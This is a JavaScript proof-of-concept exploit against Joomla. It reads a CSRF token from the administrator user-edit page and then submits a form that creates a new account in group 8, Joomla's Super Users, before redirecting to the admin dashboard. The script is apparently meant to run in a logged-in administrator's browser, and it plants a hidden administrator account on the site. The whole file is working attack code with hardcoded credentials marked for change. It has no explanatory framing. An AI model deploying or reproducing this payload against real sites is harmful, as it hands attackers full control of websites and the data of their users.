function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  return;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET TOKENS (CSRF)
  return await getTokens(joomlaUriPathNewUser)
    .then(result => {
      displayLogMsg('CSRF token: ' + csrfToken);
      // SEND REQUEST - CREATE NEW USER ACCOUNT
      createNewUserAccount(csrfToken);
    });
}
async function getTokens(inputUri) {
  return await getReponseBody(inputUri)
    .then(responseBody => {
      csrfToken = responseBody.match(/"csrf.token":"([^"]*?)"/)[1];
    });
}
async function getReponseBody(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text());
}
async function createNewUserAccount(inputCsrfToken) {
  const requestData = {
    'jform[name]': newAccountUsername,
    'jform[username]': newAccountUsername,
    'jform[password]': newAccountPassword,
    'jform[password2]': newAccountPassword,
    'jform[email]': newAccountEmail,
    'jform[registerDate]': '',
    'jform[lastvisitDate]': '',
    'jform[lastResetTime]': '',
    'jform[resetCount]': '0',
    'jform[sendEmail]': '0',
    'jform[block]': '0',
    'jform[requireReset]': '0',
    'jform[id]': '0',
    'jform[groups][]': '8',
    'jform[params][admin_style]': '',
    'jform[params][admin_language]': '',
    'jform[params][language]': '',
    'jform[params][editor]': '',
    'jform[params][timezone]': '',
    'task': 'user.apply',
    [inputCsrfToken]: '1'
  };
  const requestFormData = new FormData();
  for(const key in requestData) {
    requestFormData.append(key, requestData[key]);
  }
  displayLogMsg('SENDING REQUEST (CREATE NEW USER ACCOUNT)');
  fetch(joomlaUriPathNewUser, {
    method: 'POST',
    body: requestFormData
  })
    .then(response => response.text().then(data => {
      displayLogMsg('   RESPONSE: ' + response.status);
      window.location.replace(joomlaUriPathDashboard);
    }));
}
// HARDCODED VALUES
const newAccountUsername = 'pocuser';               // !!! CHANGE THIS !!!
const newAccountPassword = 'M4oslW1mQlm9cLGXyVba';  // !!! CHANGE THIS !!!
const newAccountEmail = 'pocuser@pocuser.localhost';// !!! CHANGE THIS !!!
const joomlaUriPathWebRoot = '/';                   // !!! CHANGE THIS !!!
const joomlaUriPathNewUser = joomlaUriPathWebRoot + 'administrator/index.php?option=com_users&view=user&layout=edit';
const joomlaUriPathDashboard = joomlaUriPathWebRoot + 'administrator/index.php';
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
